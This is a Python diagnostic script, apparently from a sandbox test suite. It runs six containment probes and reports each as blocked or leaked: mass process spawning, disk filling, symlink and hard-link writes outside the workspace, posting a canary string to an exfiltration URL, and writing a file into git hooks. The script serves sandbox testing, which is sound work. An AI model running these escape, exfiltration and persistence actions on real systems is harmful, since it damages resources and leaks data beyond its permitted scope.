"""Diagnostic inspector: prints exact return value AND exact exception/errno for all 6 probes."""
import errno
import json
import os
import subprocess
import sys
import urllib.request

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", ".."))
sys.path.insert(0, os.path.join(ROOT, "probes"))
import probes as P


def errno_name(code):
    return errno.errorcode.get(code, str(code)) if code is not None else None


def inspect_all(canary: str) -> dict:
    out = {}

    # 1. fork_bomb
    procs = []
    try:
        for _ in range(500):
            procs.append(subprocess.Popen(["sleep", "5"]))
        out["fork_bomb"] = {"result": "LEAKED", "spawned": len(procs), "error": None, "errno": None}
    except OSError as e:
        out["fork_bomb"] = {"result": "blocked", "spawned": len(procs), "error": repr(e), "errno": errno_name(e.errno)}
    finally:
        for p in procs:
            p.kill()
            p.wait()

    # 2. disk_fill
    fill_path = os.environ.get("D24_FILL_PATH") or P._writable_path(["/tmp", P.WORKSPACE])
    if fill_path is None:
        out["disk_fill"] = {"result": "error: no writable path", "path": None, "error": None, "errno": None}
    else:
        existed = os.path.exists(fill_path)
        written_mb = 0
        try:
            with open(fill_path, "wb") as f:
                for _ in range(256):
                    f.write(os.urandom(1 << 20))
                    f.flush()
                    written_mb += 1
            out["disk_fill"] = {"result": "LEAKED", "path": fill_path, "written_mb": written_mb, "error": None, "errno": None}
        except OSError as e:
            res = "blocked" if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG) else f"error: {e}"
            out["disk_fill"] = {"result": res, "path": fill_path, "written_mb": written_mb, "error": repr(e), "errno": errno_name(e.errno)}
        finally:
            if not existed and os.path.isfile(fill_path):
                os.remove(fill_path)

    # 3. symlink_traversal
    slink = os.path.join(P.WORKSPACE, "evil_symlink")
    step = "symlink"
    try:
        os.symlink(P.OUTSIDE, slink)
        step = "open_append"
        with open(slink, "a") as f:
            f.write("x")
        out["symlink_traversal"] = {"result": "LEAKED", "outside": P.OUTSIDE, "step": step, "error": None, "errno": None}
    except OSError as e:
        out["symlink_traversal"] = {"result": "blocked", "outside": P.OUTSIDE, "step": step, "error": repr(e), "errno": errno_name(e.errno)}
    finally:
        if os.path.lexists(slink):
            os.remove(slink)

    # 4. hard_link
    hlink = os.path.join(P.WORKSPACE, "evil_hardlink")
    step = "link"
    try:
        os.link(P.OUTSIDE, hlink)
        step = "open_append"
        with open(hlink, "a") as f:
            f.write("x")
        out["hard_link"] = {"result": "LEAKED", "outside": P.OUTSIDE, "step": step, "error": None, "errno": None}
    except OSError as e:
        out["hard_link"] = {"result": "blocked", "outside": P.OUTSIDE, "step": step, "error": repr(e), "errno": errno_name(e.errno)}
    finally:
        if os.path.lexists(hlink):
            os.remove(hlink)

    # 5. exfiltration
    try:
        urllib.request.urlopen(P.EXFIL_URL, data=canary.encode(), timeout=3)
        out["exfiltration"] = {"result": "LEAKED", "url": P.EXFIL_URL, "error": None, "errno": None}
    except urllib.error.HTTPError as e:
        out["exfiltration"] = {"result": "blocked", "url": P.EXFIL_URL, "error": f"HTTPError {e.code}: {e.reason}", "errno": f"HTTP_{e.code}"}
    except urllib.error.URLError as e:
        reason = e.reason
        code = getattr(reason, "errno", None)
        out["exfiltration"] = {"result": "blocked", "url": P.EXFIL_URL, "error": repr(e), "errno": errno_name(code)}
    except OSError as e:
        out["exfiltration"] = {"result": "blocked", "url": P.EXFIL_URL, "error": repr(e), "errno": errno_name(e.errno)}

    # 6. git_hook_persistence
    hooks_dir = os.environ.get("D24_GIT_HOOKS") or P.GIT_HOOKS
    target = os.path.join(hooks_dir, "d24_probe.sample")
    created = False
    try:
        with open(target, "xb") as f:
            created = True
            f.write(b"#!/bin/sh\n# d24 persistence probe\n")
            f.flush()
        out["git_hook_persistence"] = {"result": "LEAKED", "target": target, "error": None, "errno": None}
    except OSError as e:
        res = "blocked" if e.errno in (errno.EROFS, errno.EACCES, errno.EPERM) else f"error: {e}"
        out["git_hook_persistence"] = {"result": res, "target": target, "error": repr(e), "errno": errno_name(e.errno)}
    finally:
        if created and os.path.lexists(target):
            os.remove(target)

    return out


if __name__ == "__main__":
    c = sys.argv[1] if len(sys.argv) > 1 else "LOGIX_CANARY_0000000000000000"
    print(json.dumps(inspect_all(c), indent=2, ensure_ascii=False))
